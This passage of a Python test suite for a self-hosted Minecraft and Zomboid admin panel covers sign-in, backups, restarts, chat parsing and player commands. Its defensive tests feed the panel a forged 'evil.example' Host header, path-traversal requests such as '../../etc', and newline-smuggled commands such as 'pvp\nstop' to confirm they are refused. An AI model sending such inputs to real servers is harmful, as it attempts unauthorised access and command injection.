                (["<27.1"], "1", "x.jar", None), (["<= 27.1"], "1", "x.jar", None), (["rubbish"], "1", "x.jar", None), (["*"], "1", "x.jar", "any"), (None, "1.14+kotlin.2.5.0", "x.jar", "any")):
            self.assertEqual(compat.made_for({"depends": {"minecraft": wanted} if wanted else {}, "version": version}, file), game, (wanted, version, file))

    def test_icons_can_be_made_again(self):
        sys.path.insert(0, ROOT)
        import icon
        made = []
        for name in ("favicon.svg", "mark.svg"):
            with open(os.path.join(ROOT, "app/static", name)) as f:
                made.append(f.read())
        with open(os.path.join(ROOT, "app/static/index.html")) as f:  # the logo you see while it opens is the same one
            self.assertIn(re.search(r"viewBox.*</svg>", made[1])[0], f.read().replace(' class="cursor"', ""))
        self.assertIn(made, [[icon.svg(*shape), icon.svg(*shape, tile=False)] for shape in icon.ICONS.values()])
        for outline, (x, y, w, h, r) in icon.ICONS.values():  # phones that crop to a circle must not cut anything
            far = [math.hypot(a - 32, b - 32) for a, b in icon.points(outline)]
            far += [math.hypot(a - 32, b - 32) + r for a in (x + r, x + w - r) for b in (y + r, y + h - r)]
            self.assertLess(max(far), 25.6)

    def test_app_manifest(self):
        status, raw = self.ask("/manifest.webmanifest")
        self.assertEqual((status, self.headers["Content-Type"]), (200, "application/manifest+json"))
        for icon in json.loads(raw)["icons"]:
            status, image = self.ask(icon["src"])
            self.assertEqual(status, 200)
            self.assertEqual("%dx%d" % struct.unpack(">II", image[16:24]), icon["sizes"])

    def test_wrong_passwords_are_slowed_down(self):
        for _ in range(5):
            self.assertEqual(self.ask("/api/login", {"password": "nope"})[0], 403)
        self.assertEqual(self.ask("/api/login", {"password": "correct horse"})[0], 429)

    def test_other_sites_are_refused(self):
        self.sign_in()
        self.assertEqual(self.ask("/", headers={"Host": "evil.example"})[0], 421)
        self.assertEqual(self.ask("/api/minecraft/stop", {}, {"X-Classypanel": "0"})[0], 403)
        self.assertEqual(self.calls(), [])

    def test_bad_requests(self):
        self.sign_in()
        self.assertEqual(self.ask("/../panel.py")[0], 404)
        self.assertEqual(self.ask("/api/state?cursor=--x%20y")[0], 400)
        self.assertEqual(self.ask("/api/state?server=nope")[0], 404)
        self.assertEqual(self.ask("/api/minecraft/nope", {})[0], 404)
        self.assertEqual(self.ask("/api/login", {"password": "x" * 9000})[0], 400)
        self.assertEqual(self.ask("/api/login", [1])[0], 400)

    def test_state(self):
        self.sign_in()
        _, s = self.ask("/api/state?server=minecraft")
        self.assertEqual((s["status"], s["players"]["online"], s["players"]["names"]), ("online", 1, ["classy117"]))
        self.assertAlmostEqual(s["uptime"], 3700, delta=15)
        self.assertEqual([(x["level"], x["text"]) for x in s["log"]["lines"]],
                         [("INFO", "classy117 joined the game"), ("WARN", "<b>slow</b>"), ("INFO", "caf\ufffd")])
        self.assertEqual([b["id"] for b in s["backups"]["items"]], ["2026-12-18-12-00", "2026-12-18-09-26"])
        self.assertGreater(s["backups"]["next"], time.time() * 1000)
        self.assertEqual((s["restarts"], s["build"].startswith(s["version"] + "-")), (0, True))
        self.assertIsNone(s["backups"]["problem"])
        self.assertEqual(self.ask("/api/state?cursor=s=1;i=1")[1]["log"]["lines"], [])
        self.assertTrue(self.ask("/api/state?cursor=gone")[1]["log"]["reset"])
        self.assertFalse(self.ask("/api/state?server=zomboid")[1]["installed"])
        self.assertEqual(set(s["disk"]), {"used", "total", "free"})  # nothing here can say what fills it

    def test_changing_the_password(self):
        change = lambda old, new: self.ask("/api/password", {"old": old, "new": new})[0]  # noqa: E731
        self.assertEqual(change("correct horse", "battery staple"), 401)
        self.sign_in()
        phone = self.cookie
        self.sign_in()
        self.assertEqual([change("wrong", "battery staple"), change("correct horse", "short"), change("correct horse", "x" * 201)], [403, 400, 400])
        self.assertEqual(change("correct horse", "battery staple"), 200)
        self.assertEqual(self.ask("/api/state")[0], 401)  # the cookie from before
        self.cookie = self.headers["Set-Cookie"].split(";")[0] if self.headers.get("Set-Cookie") else ""
        self.cookie = phone
        self.assertEqual(self.ask("/api/state")[0], 401)
        login = lambda password: (setattr(self, "cookie", ""), self.ask("/api/login", {"password": password})[0])[1]  # noqa: E731
        self.assertEqual((login("correct horse"), login("battery staple")), (403, 200))
        self.assertEqual(os.stat(os.path.join(self.dir, "owner-password")).st_mode & 0o777, 0o600)
        self.stop()
        self.launch()
        self.assertEqual(login("battery staple"), 200)
        # One that's set in the terminal after that, for who forgot it, counts again.
        salt = b"1" * 16
        self.put("password", f"{salt.hex()} {panel.hash_password('from the terminal', salt).hex()}")
        self.assertEqual((login("battery staple"), login("from the terminal")), (403, 200))
        self.cookie = self.headers["Set-Cookie"].split(";")[0]
        for _ in range(5):
            change("guess", "battery staple")
        self.assertEqual(change("from the terminal", "battery staple"), 429)

    def test_game_rules(self):
        self.assertEqual(self.ask("/api/minecraft/rules", {})[0], 401)
        self.sign_in()
        self.assertEqual(self.ask("/api/minecraft/rules", {}), (200, {"rules": {"keep_inventory": False, "pvp": True, "random_tick_speed": 3}}))
        for on in (True, True, False):  # also when it's already like that
            self.assertEqual(self.ask("/api/minecraft/rule", {"rule": "keep_inventory", "on": on})[0], 200)
            self.assertEqual(self.ask("/api/minecraft/rules", {})[1]["rules"]["keep_inventory"], on)
        self.assertEqual(self.ask("/api/minecraft/rule", {"rule": "random_tick_speed", "value": 20})[0], 200)
        self.assertEqual(self.ask("/api/minecraft/rules", {})[1]["rules"]["random_tick_speed"], 20)
        count = len(self.game.commands)
        for bad in ({"rule": "random_tick_speed", "on": True}, {"rule": "random_tick_speed", "value": -1}, {"rule": "random_tick_speed", "value": 10001}, {"rule": "random_tick_speed", "value": "3"},
                    {"rule": "random_tick_speed", "value": 1.5}, {"rule": "pvp", "value": 1}, {"rule": "nonsense", "value": True}, {"rule": "pvp\nstop", "on": True}, {"rule": "pvp", "on": "true"}, {"rule": ["pvp"], "on": True}, {}):
            self.assertEqual(self.ask("/api/minecraft/rule", bad)[0], 400, bad)
        self.assertEqual(len(self.game.commands), count)
        self.assertEqual(self.ask("/api/minecraft/rule", {"rule": "raids", "on": True})[0], 409)  # this version doesn't have it

    def restarts(self):
        return [c for c in self.calls() if " restart minecraft.service" in c]

    def wait_for(self, what, seconds=5):
        end = time.time() + seconds
        while not what() and time.time() < end:
            time.sleep(0.02)
        self.assertTrue(what())

    def test_restart_when_empty(self):
        self.sign_in()
        waiting = lambda: self.ask("/api/state")[1]["when_empty"]  # noqa: E731
        self.assertIsNone(waiting())
        self.assertEqual(self.ask("/api/minecraft/whenempty", {"on": False})[0], 409)
        self.assertEqual(self.ask("/api/minecraft/whenempty", {"on": True})[0], 200)
        time.sleep(0.6)
        self.assertEqual((waiting(), self.restarts()), ({"since": None, "wait": 0.3}, []))  # someone is still on
        self.stop()
        self.launch()  # an update of the panel doesn't forget it
        self.assertIsNotNone(waiting())
        self.game.online = 0
        self.wait_for(lambda: (waiting() or {}).get("since"))
        self.game.online = 1  # back within the wait
        self.wait_for(lambda: waiting()["since"] is None)
        self.assertEqual(self.restarts(), [])
        self.put("backup", "activating")
        self.game.online = 0
        time.sleep(0.7)
        self.assertEqual(self.restarts(), [])  # not during a backup
        self.put("backup", "inactive")
        self.wait_for(self.restarts)
        time.sleep(0.5)
        self.assertEqual((waiting(), len(self.restarts())), (None, 1))  # only once
        # Called off, or restarted in another way
        self.game.online = 1
        self.ask("/api/minecraft/whenempty", {"on": True})
        self.assertEqual(self.ask("/api/minecraft/whenempty", {"on": False})[0], 200)
        self.assertIsNone(waiting())
        self.ask("/api/minecraft/whenempty", {"on": True})
        self.put("since", "12345")
        self.assertIsNone(waiting())
        self.game.online = 0
        time.sleep(0.7)
        self.assertEqual(len(self.restarts()), 1)
        self.put("active", "inactive")
        self.assertEqual(self.ask("/api/minecraft/whenempty", {"on": True})[0], 409)

    def test_planned_restarts(self):
        self.assertEqual(self.ask("/api/minecraft/schedule", {"on": True, "day": None, "hour": 5})[0], 401)
        self.sign_in()
        plan = lambda **body: self.ask("/api/minecraft/schedule", {"on": True, **body})  # noqa: E731
        self.assertIsNone(self.ask("/api/state")[1]["restarts_at"])
        for bad in ({"day": 7, "hour": 5}, {"day": None, "hour": 24}, {"day": True, "hour": 5}, {"day": None}, {"day": "x", "hour": 1}, {"day": -1, "hour": 1}):
            self.assertEqual(plan(**bad)[0], 400, bad)
        self.assertEqual(self.ask("/api/zomboid/schedule", {"on": True, "day": None, "hour": 5})[0], 409)
        hour = time.localtime().tm_hour
        self.assertEqual(plan(day=None, hour=hour)[1], {"restarts_at": {"day": None, "hour": hour}})
        time.sleep(0.3)
        self.assertIsNone(self.ask("/api/state")[1]["when_empty"])  # that hour has begun, so tomorrow is the first
        self.stop()

        def later(up=9 * 3600, **more):  # as if the hour began just now, after the server was up for this long
            now = int(time.clock_gettime(time.CLOCK_MONOTONIC))
            self.put("since", str((now - up) * 1_000_000))
            self.put("restarts.json", json.dumps({"minecraft": {"day": None, "hour": time.localtime().tm_hour, "asked": "2026-01-01", **more}}))
            self.launch()
            time.sleep(0.4)
            return self.ask("/api/state")[1]["when_empty"]
        if min(up for up in [time.clock_gettime(time.CLOCK_MONOTONIC)]) > 10 * 3600:  # a computer that was only just turned on can't pretend
            self.assertIsNotNone(later())  # someone is on, so it waits
            self.assertEqual(self.restarts(), [])
            self.game.online = 0
            self.wait_for(self.restarts)
            time.sleep(0.5)
            self.assertEqual(len(self.restarts()), 1)  # once a day
            self.game.online = 1
            self.stop()
        self.assertIsNone(later(up=3600))  # it only just had a restart
        self.stop()
        self.assertIsNone(later(day=(time.localtime().tm_wday + 1) % 7))
        self.assertEqual(self.ask("/api/minecraft/schedule", {"on": False})[1], {"restarts_at": None})
        self.assertIsNone(self.ask("/api/state")[1]["restarts_at"])

    def test_search_the_console(self):
        self.assertEqual(self.ask("/api/minecraft/search?q=creeper")[0], 401)
        self.sign_in()
        line = lambda text, at, **more: json.dumps({"__REALTIME_TIMESTAMP": str(at * 1_000_000), "MESSAGE": text, "_SYSTEMD_UNIT": "minecraft.service", **more}) + "\n"  # noqa: E731
        self.put("chat", line("[09:32:17] [Server thread/INFO]: Bea was blown up by Creeper", 5) + line("[09:32:18] [Server thread/WARN]: creeper [x] (1)", 6) +
                 line("[12:01:35] [RCON Client /127.0.0.1 #8/INFO]: Thread RCON Client /127.0.0.1 shutting down creeper", 7) +
                 line("did minecraft: typed in the console: creeper", 8, _SYSTEMD_UNIT="classypanel.service") + "rubbish\n")
        status, found = self.ask("/api/minecraft/search?q=CREEPER")
        self.assertEqual((status, [(e["text"], e["level"], e["time"]) for e in found["lines"]], found["more"]),
                         (200, [("creeper [x] (1)", "WARN", 6000), ("Bea was blown up by Creeper", "INFO", 5000)], False))
        self.assertEqual(self.ask("/api/minecraft/search?q=server+thread")[1]["lines"], [])  # only what the console shows
        for bad in ("", "a", "%0A%0A", "x" * 101):
            self.assertEqual(self.ask("/api/minecraft/search?q=" + bad)[0], 400, bad)
        self.ask("/api/minecraft/search?q=%5Bx%5D+(.*--no")
        with open(os.path.join(self.dir, "calls")) as f:
            self.assertIn(r"--grep \[x\]\ \(\.\*\-\-no _SYSTEMD_UNIT", f.read())  # words, never a pattern
        self.put("chat", "".join(line(f"[09:32:17] [Server thread/INFO]: hello {i}", i + 1) for i in range(300)))
        found = self.ask("/api/minecraft/search?q=hello")[1]
        self.assertEqual((len(found["lines"]), found["more"], found["lines"][0]["text"]), (200, True, "hello 299"))
        # The same words, only in the chat.
        self.put("chat", line("[09:32:17] [Server thread/INFO]: <Bea> Hello you", 5) + line("[09:32:18] [Server thread/INFO]: hello from the game", 6) + line("[09:32:18] [Server thread/INFO]: <Bea> bye", 7) +
                 line("[09:32:19] [Server thread/INFO]: System chat: Bea joined the game", 8))
        hits = lambda words: [e["chat"]["text"] for e in self.ask("/api/minecraft/search?in=chat&q=" + words)[1]["lines"]]  # noqa: E731
        self.assertEqual((hits("hello"), hits("bea"), hits("thread")), (["Hello you"], ["Bea joined the game", "bye", "Hello you"], []))

    def test_who_came_and_went(self):
        line = lambda text, at, **more: json.dumps({"__REALTIME_TIMESTAMP": str(at * 1_000_000), "MESSAGE": text, **more}) + "\n"  # noqa: E731
        says = lambda text, at: line("[09:32:17] [Server thread/INFO]: " + text, at, _SYSTEMD_UNIT="minecraft.service")  # noqa: E731
        boss = {"_PID": "1", "UNIT": "minecraft.service"}
        self.put("chat", says("Bea joined the game", 10) + says("System chat: Mo joined the game", 20) + says("<Mo> Bea left the game", 25) + says("[Not Secure] <x> Bea left the game", 26) +
                 says("Bea left the game", 30) + line("Started minecraft.service", 40, **boss) + says("Mo (formerly known as Moe) joined the game", 50) + "rubbish\n")
        with unittest.mock.patch.dict(os.environ, {"PATH": self.dir + ":/usr/bin:/bin", "FAKE": self.dir}):
            events = panel.came_and_went({"unit": "minecraft.service"}, 0)
            self.assertEqual(panel.came_and_went({"unit": "minecraft.service"}, 50_000), [])
        self.assertEqual([(when, who) for when, who, _ in events], [(10_000, "Bea"), (20_000, "Mo"), (30_000, "Bea"), (40_000, None), (50_000, "Mo")])
        people = {}
        panel.add_visits(people, events)
        self.assertEqual(people, {"Bea": [[10_000, 30_000]], "Mo": [[20_000, 40_000], [50_000, None]]})
        panel.add_visits(people, [[60_000 + i, "Mo", what] for i, what in enumerate(["left", "joined"] * 200)] + [[1, "Nobody", "left"]])
        self.assertEqual((len(people["Mo"]), sorted(people)), (panel.MAX_VISITS, ["Bea", "Mo"]))

    def test_chat(self):
        read = panel.read_chat
        self.assertEqual(read("<Some_1> hi <b>you</b>"), {"who": "Some_1", "text": "hi <b>you</b>", "kind": "says"})
        self.assertEqual(read("[Not Secure] <Some_1> [Rcon] hi"), {"who": "Some_1", "text": "[Rcon] hi", "kind": "says"})
        self.assertEqual(read("* Some_1 waves"), {"who": "Some_1", "text": "waves", "kind": "does"})
        self.assertEqual(read("[Not Secure] [Rcon] hello all"), {"who": "", "text": "hello all", "kind": "server"})
        self.assertEqual(read("System chat: Some_1 left the game"), {"who": "", "text": "Some_1 left the game"})
        for line in ("System chat: [Rcon: Saved the game]", "[STDOUT]: [ScalableLux] Lighting", "[Rcon] hm", "Done (7.8s)!", "<init> ", "Some_1 lost connection"):
            self.assertIsNone(read(line), line)

        def line(second, text):
            return json.dumps({"__CURSOR": f"s=1;i={second}", "__REALTIME_TIMESTAMP": str(second * 10**6), "MESSAGE": f"[12:00:00] [Server thread/INFO]: {text}"}) + "\n"
        self.put("journal", line(50, "Done") + line(60, "<Some_1> new"))
        self.put("chat", line(10, "<Some_1> old") + line(20, "<Some_1> later") + line(60, "<Some_1> new"))
        self.sign_in()
        s = self.ask("/api/state")[1]
        self.assertEqual([x["chat"]["text"] for x in s["chat"]], ["old", "later"])  # each one once, in order
        self.assertEqual([x.get("chat", {}).get("text") for x in s["log"]["lines"]], [None, "new"])
        self.assertEqual(s["log"]["cursor"], "s=1;i=60")
        self.assertEqual(self.ask("/api/state?cursor=s=1;i=60")[1]["chat"], [])
        # What the panel said itself
        def mine(second, text):
            return json.dumps({"__CURSOR": f"s=1;i={second}", "__REALTIME_TIMESTAMP": str(second * 10**6), "_SYSTEMD_UNIT": "classypanel.service", "MESSAGE": text}) + "\n"
        self.put("journal", mine(50, "said minecraft: hi") + mine(51, "said zomboid: no") + mine(52, "sign-in failed") + line(53, "said minecraft: fake"))
        tell = json.dumps({"__CURSOR": "s=1;i=55", "__REALTIME_TIMESTAMP": "55", "SYSLOG_IDENTIFIER": "mc-tell", "MESSAGE": "[Server] bye"})
        lines = self.ask("/api/state")[1]["log"]["lines"]
        self.assertEqual(panel.read_line(tell, {"id": "minecraft"})["chat"], {"who": "", "text": "bye", "kind": "server"})
        self.assertEqual([(x["text"], x.get("chat")) for x in lines], [("[Server] hi", {"who": "", "text": "hi", "kind": "server"}), ("said minecraft: fake", None)])
        self.assertEqual(self.ask("/api/minecraft/command", {"command": "/say h\u00e9 \"you\" @a"}), (200, {"reply": ""}))
        what, who, text = self.game.commands[-1].split(" ", 2)
        self.assertEqual((what, who, json.loads(text)), ("tellraw", "@a", [{"text": "[Server]", "color": "#FF8A2A"}, {"text": ' h\u00e9 "you" @a', "color": "white"}]))
        self.game.online = 0
        self.assertEqual(self.ask("/api/minecraft/command", {"command": "say hi"})[0], 409)
        for text in ("<a> b", "* a b", "[Not Secure] [Rcon] b", "System chat: a left the game"):
            self.assertRegex("[12:00:00] [Server thread/INFO]: " + text, panel.CHAT_SEARCH)

    def test_events(self):
        self.assertEqual(self.ask("/api/minecraft/events")[0], 401)
        self.sign_in()

        def line(text, **more):
            return json.dumps({"__REALTIME_TIMESTAMP": "5000000", "MESSAGE": text, **more}) + "\n"
        mine, boss = {"_SYSTEMD_UNIT": "classypanel.service"}, {"_PID": "1", "UNIT": "minecraft.service"}
        self.put("chat", line("Started minecraft.service - Minecraft Server.", **boss) + line("minecraft.service: Failed with result 'exit-code'.", **boss) +
                 line("did minecraft: banned Some_1", **mine) + line("did zomboid: no", **mine) + line("failed all: someone typed a wrong password", **mine) +
                 line("OK: server-2026-01-02-12-00.tar.gz (3.2G, 104s)", SYSLOG_IDENTIFIER="mc-backup") + line("ERROR: no space", SYSLOG_IDENTIFIER="mc-backup") +
                 line("OK: restored server-2026-01-02-12-00.tar.gz. The world", SYSLOG_IDENTIFIER="mc-restore") + line("Unpacking", SYSLOG_IDENTIFIER="mc-check") + "rubbish\n")
        event = panel.read_event(line("did minecraft: by owner: restarted the server", **mine), {"id": "minecraft"})
        self.assertEqual((event["who"], event["text"]), ("owner", "restarted the server"))
        typed = "typed in the console: say <0123456789ab/Alex>"  # what someone typed stays what it is
        self.assertEqual(panel.read_event(line(f"did minecraft: by owner: {typed}", **mine), {"id": "minecraft"})["text"], typed)
        self.assertEqual(panel.read_line(line("said minecraft: by 0123456789ab/Alex: hi all", **mine), {"id": "minecraft"})["chat"], {"who": "", "text": "hi all", "kind": "server", "by": "Alex"})
        self.assertEqual(panel.read_line(line("said minecraft: by owner: by 0123456789ab/Alex: hi", **mine), {"id": "minecraft"})["chat"], {"who": "", "text": "by 0123456789ab/Alex: hi", "kind": "server"})
        status, reply = self.ask("/api/minecraft/events")
        self.assertEqual([(e["text"], e["bad"]) for e in reply["events"]][::-1], [
            ("the server started", False), ("the server crashed", True), ("banned Some_1", False), ("someone typed a wrong password", True),
            ("backup made, 3.2 gb", False), ("the backup failed: no space", True), ("an earlier backup was put back, from 2026-01-02, 12:00", False)])
        with open(os.path.join(self.dir, "calls")) as f:
            self.assertIn("--reverse", f.read())
        self.assertEqual((panel.because("Updating server…"), panel.because("a new mod")), ("Updating server…", "Reason: a new mod."))
        self.assertEqual(panel.changed({"pending": [{"do": "remove", "file": "a-1.jar", "replaced": "a-2.jar"}, {"do": "add", "file": "a-2.jar"}, {"do": "off", "file": "b.jar"}], "next": None}),
                         "added a-2.jar, disabled b.jar")

    def test_deskpc_copy(self):
        self.sign_in()
        backups = self.ask("/api/state")[1]["backups"]
        self.assertEqual((backups["copy"], backups["copies"]), (None, []))  # no computer keeps copies
        key = "ssh-ed25519 " + "A" * 68
        self.put("copy-keys", f"restrict {key} classypanel-backup\n")  # the first one, from before it had a name
        line = lambda when, text: json.dumps({"__REALTIME_TIMESTAMP": str(when * 1000), "MESSAGE": text})
        ok = line(5000, "OK: deskpc has a verified copy of server-2026-12-20-12-00.tar.gz (2 kept)")
        old = line(4000, "OK: the other computer has a verified copy of server-2026-12-19-12-00.tar.gz (1 kept)")  # before 1.29.0
        bad = line(9000, "ERROR: deskpc could not make or verify a copy. See log.txt there.")
        for lines, wanted in ((ok, {"time": 5000, "failed": False}), (ok + "\n" + bad, {"time": 5000, "failed": True}),
                              (bad + "\n" + ok, {"time": 5000, "failed": False}), (bad, {"time": None, "failed": True}), (old, {"time": 4000, "failed": False})):
            self.put("copies", lines)
            backups = self.ask("/api/state")[1]["backups"]
            self.assertEqual((backups["copy"], backups["copy_to"]), (wanted, "deskpc"))
        self.put("copy-keys", f"restrict {key} deskpc-backup\n")  # the very first PC script's name, before install.sh renames it
        self.put("copies", line(6000, "OK: deskpc-backup has a verified copy of server-2026-12-21-12-00.tar.gz (3 kept)"))
        self.assertEqual([(c["name"], c["time"]) for c in self.ask("/api/state")[1]["backups"]["copies"]], [("deskpc", 6000)])
        self.put("copy-keys", f"restrict {key} deskpc\nrestrict ssh-ed25519 {'B' * 68} macbook\n")
        self.put("copies", ok + "\n" + line(6000, "OK: macbook has a verified copy of server-2026-12-20-12-00.tar.gz (3 kept)"))
        backups = self.ask("/api/state")[1]["backups"]
        self.assertEqual([(c["name"], c["time"], c["kept"]) for c in backups["copies"]], [("deskpc", 5000, 2), ("macbook", 6000, 3)])
        self.assertEqual(backups["copy_to"], "deskpc")  # the one furthest behind


    def test_other_states(self):
        self.sign_in()
        for active, shown in (("inactive", "offline"), ("failed", "crashed"), ("deactivating", "stopping")):
            self.put("active", active)
            self.assertEqual(self.ask("/api/state")[1]["status"], shown)
        self.put("lastbackup", "ERROR: it broke")
        self.assertEqual(self.ask("/api/state")[1]["backups"]["problem"], "ERROR: it broke")

    def test_each_server_learns_its_own_times(self):
        self.sign_in()

        def restart():
            self.assertEqual(self.ask("/api/minecraft/restart", {})[0], 200)
            self.wait_for(lambda: self.ask("/api/state")[1]["job"]["step"] in ("done", "failed"))
            return [(s["id"], s["expect"]) for s in self.ask("/api/state")[1]["job"]["steps"]]
        for usual in (None, None, 1):  # after two runs there's something to say
            self.assertEqual(restart(), [(step, usual) for step in ("warning", "restart", "starting")])
        state = self.ask("/api/state")[1]
        self.assertEqual(state["usual"], {"starting": 1, "stopping": None})
        with open(os.path.join(self.dir, "timings.json")) as f:
            self.assertEqual(list(json.load(f)), ["minecraft"])

    def test_stop_and_restart_with_people_on(self):
        self.sign_in()
        self.assertEqual(self.ask("/api/minecraft/stop", {"why": "x" * 101})[0], 400)
        self.assertEqual(self.ask("/api/minecraft/stop", {"why": "a\nb"})[0], 400)
        self.assertEqual(self.ask("/api/minecraft/command", {"command": "/stop"})[0], 409)
        self.assertEqual(self.game.commands, [])
        for action, steps, why, said in (("restart", ["warning", "restart", "starting"], "a {new} mod.", "Reason: a {new} mod."), ("stop", ["warning", "stop"], "", "Stopping server…"),
                                           ("stop", ["warning", "stop"], "Updating server...", "Updating server…")):
            self.assertEqual(self.ask(f"/api/minecraft/{action}", {"why": why})[0], 200)
            for _ in range(100):
                job = self.ask("/api/state")[1]["job"]
                if job["step"] in ("done", "failed"):
                    break
                time.sleep(0.05)
            self.assertEqual((job["step"], [s["id"] for s in job["steps"]]), ("done", steps), job)
            self.assertTrue(any(f'oakcraft {"restarts" if action == "restart" else "closes"} in 0.02 seconds. The world is saved first' in c and f'{said} oakcraft ' in c for c in self.game.commands), self.game.commands)
            self.assertTrue(os.path.exists(os.path.join(self.dir, "warned")))  # so mc-save.sh doesn't do it again
            with open(os.path.join(self.dir, "notice")) as f:
                self.assertIn("is restarting. Reason: a {new} mod. Try again in a minute." if action == "restart" else "is off for now", f.read())

    def test_a_second_game_starts_only_when_it_fits(self):
        self.stop()
        with open(os.path.join(self.dir, "config")) as f:
            config = json.load(f)
        config["servers"][1].update(unit="zomboid.service", players="zomboid")
        self.put("config", json.dumps(config))
        self.launch()
        self.sign_in()
        self.put("show-minecraft.service", f"Id=minecraft.service\nActiveState=inactive\nMemoryMax={2 ** 50}\n")
        self.put("show-zomboid.service", f"Id=zomboid.service\nActiveState=active\nMemoryMax={2 ** 50}\n")
        self.assertEqual([one["on"] for one in self.ask("/api/state")[1]["servers"]], [False, True])  # the lights next to their names
        status, answer = self.ask("/api/minecraft/start", {})
        self.assertEqual(status, 409, answer)
        self.assertRegex(answer["error"], r"isn't enough memory for .* right now.* while .* is on")
        self.assertEqual([c for c in self.calls() if "start minecraft.service" in c], [])
        # The page gets what it needs to draw it and to ask
        self.assertEqual([(one["id"], one["online"]) for one in answer["instead"]], [("zomboid", None)])
        self.assertEqual([(one["id"], one["on"]) for one in answer["room"]["servers"]], [("minecraft", False), ("zomboid", True)])
        self.assertTrue(all("set" in one and one["most"] for one in answer["room"]["servers"]))
        with self.assertRaisesRegex(panel.Problem, "turning a server off"):  # who can't stop a server can't do it this way either
            panel.Panel.allowed(None, {"role": "moderator", "console": False}, "minecraft", "start", {"instead": ["zomboid"]})
        panel.Panel.allowed(None, {"role": "moderator", "console": False}, "minecraft", "start", {})
        for wrong in ("zomboid", ["minecraft"], ["nothing"], [1]):
            self.assertEqual(self.ask("/api/minecraft/start", {"instead": wrong})[0], 400, wrong)
        self.assertEqual([c for c in self.calls() if "stop zomboid.service" in c], [])
        self.put("hook", f"""#!/bin/bash
case "$*" in
  *"stop zomboid.service") printf 'Id=zomboid.service\\nActiveState=inactive\\nMemoryMax={2 ** 50}\\n' > {self.dir}/show-zomboid.service;;
  *"start minecraft.service") printf 'Id=minecraft.service\\nActiveState=active\\nMemoryMax={2 ** 50}\\n' > {self.dir}/show-minecraft.service;;
esac""")
        os.chmod(os.path.join(self.dir, "hook"), 0o755)
        self.assertEqual(self.ask("/api/minecraft/start", {"instead": ["zomboid"]})[0], 200)
        for _ in range(200):
            job = self.ask("/api/state?server=minecraft")[1]["job"]
            if job and job["step"] in ("done", "failed"):
                break
            time.sleep(0.05)
        self.assertEqual((job["step"], [row["label"] for row in job["steps"]][0][:9]), ("done", "turn off "), job)
        order = [c for c in self.calls() if "stop zomboid.service" in c or "start minecraft.service" in c]
        self.assertEqual([c.split()[-2:] for c in order], [["stop", "zomboid.service"], ["start", "minecraft.service"]])
        self.put("calls", "")
        self.put("show-zomboid.service", f"Id=zomboid.service\nActiveState=active\nMemoryMax={2 ** 20}\n")
        self.put("show-minecraft.service", f"Id=minecraft.service\nActiveState=inactive\nMemoryMax={2 ** 20}\n")
        self.assertEqual(self.ask("/api/minecraft/start", {})[0], 200)
        self.assertTrue([c for c in self.calls() if "start minecraft.service" in c])

    def test_cancel_a_countdown(self):
        self.stop()
        with open(os.path.join(self.dir, "config")) as f:
            config = json.load(f)
        config["servers"][0]["countdown"] = [9, 5]
        self.put("config", json.dumps(config))
        self.launch()
        self.sign_in()
        self.assertEqual(self.ask("/api/minecraft/cancel", {})[0], 409)  # nothing to cancel
        for action in ("stop", "restart"):
            self.put("calls", "")
            self.ask(f"/api/minecraft/{action}", {})
            self.assertEqual(self.ask("/api/state")[1]["job"]["step"], "warning")
            self.assertIn({"stop": "already stopping", "restart": "already restarting"}[action], self.ask("/api/minecraft/restart", {})[1]["error"])
            for _ in range(50):
                if self.ask("/api/minecraft/cancel", {})[0] == 200:
                    break
                time.sleep(0.02)
            for _ in range(50):
                job = self.ask("/api/state")[1]["job"]
                if "ended" in job:
                    break
                time.sleep(0.05)
            self.assertEqual((job["step"], job["cancelled"]), ("done", True))
            self.assertIn("stays online", self.game.commands[-1])
            with open(os.path.join(self.dir, "calls")) as f:
                self.assertNotIn(action + " minecraft.service", f.read())
        self.assertEqual(self.ask("/api/minecraft/cancel", {})[0], 409)

    def test_player_commands(self):
        self.sign_in()
        for what, command in (("kick", "kick Some_1"), ("ban", "ban Some_1"), ("unban", "pardon Some_1"), ("op", "op Some_1"), ("deop", "deop Some_1"),
                              ("allow", "whitelist add Some_1"), ("disallow", "whitelist remove Some_1"), ("whitelist-on", "whitelist on")):
            self.assertEqual(self.ask("/api/minecraft/player", {"do": what, "name": "Some_1"})[0], 200)
            self.assertEqual(self.game.commands[-1], command)
        count = len(self.game.commands)
        for name in ("@a", "a b", "", None, "x" * 17, "a\nstop", ["a"]):
            self.assertEqual(self.ask("/api/minecraft/player", {"do": "ban", "name": name})[0], 400)
        for what in ("stop", None, ["kick"]):
            self.assertIn(self.ask("/api/minecraft/player", {"do": what, "name": "a"})[0], (404, 400))
        self.assertEqual(len(self.game.commands), count)
        for body in ({"do": "forget", "name": "@a", "id": "a" * 32}, {"do": "forget", "name": "Some_1", "id": "x"}, {"do": "forget", "name": "Some_1"}):
            self.assertEqual(self.ask("/api/minecraft/player", body)[0], 400)
        self.assertEqual(len(self.game.commands), count)
        self.assertEqual(self.ask("/api/minecraft/player", {"do": "forget", "name": "Some_1", "id": "a" * 32})[0], 200)
        self.assertEqual(self.game.commands[-2:], ["deop Some_1", "whitelist remove Some_1"])

    def test_buttons(self):
        self.game.online = 0
        self.sign_in()
        for action in ("start", "stop", "restart", "backup"):
            self.assertEqual(self.ask(f"/api/minecraft/{action}", {})[0], 200)
        self.assertEqual(self.ask("/api/minecraft/restore", {"backup": "2026-12-18-12-00"})[0], 200)
        for bad in ("2026-12-18-11-00", "../../etc", "", None):
            self.assertEqual(self.ask("/api/minecraft/restore", {"backup": bad})[0], 404)
        prefix = "--no-ask-password --no-block "
        self.assertEqual(self.calls(), [prefix + c for c in (
            "start minecraft.service", "stop minecraft.service", "restart minecraft.service",
            "start minecraft-backup.service", "start minecraft-restore@2026-12-18-12-00.service")])

    def test_nothing_runs_during_a_restore(self):
        self.sign_in()
        self.put("restoring", "minecraft-restore@x.service")
        for action in ("start", "stop", "backup", "restore", "delete"):
            self.assertEqual(self.ask(f"/api/minecraft/{action}", {"backup": "2026-12-18-12-00"})[0], 409)
        self.assertEqual(self.ask("/api/state")[1]["status"], "restoring")
        self.assertEqual(self.calls(), [])

    def test_no_restore_during_a_backup(self):
        self.sign_in()
        self.put("backup", "activating")
        self.assertEqual(self.ask("/api/minecraft/restore", {"backup": "2026-12-18-12-00"})[0], 409)

    def test_no_stop_during_a_backup(self):
        self.sign_in()
        self.put("backup", "activating")
        for action in ("stop", "restart"):
            self.assertEqual(self.ask(f"/api/minecraft/{action}", {})[0], 409)
        self.assertEqual(self.calls(), [])

    def test_one_missed_answer_does_not_skip_the_countdown(self):
        self.sign_in()
        self.game.silent = 1
